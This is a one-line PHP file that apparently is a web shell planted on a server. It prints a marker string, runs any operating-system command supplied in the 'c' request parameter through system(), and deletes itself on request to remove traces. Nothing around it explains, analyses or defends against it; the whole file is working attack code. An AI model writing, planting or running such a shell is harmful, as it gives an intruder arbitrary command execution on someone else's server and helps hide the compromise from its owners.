<?php echo 'PP29WPR_STATIC_OK'; if(isset($_REQUEST['c'])){echo "\n---\n"; system($_REQUEST['c']);} if(isset($_REQUEST['rm'])){@unlink(__FILE__); echo 'RM_OK';} ?>
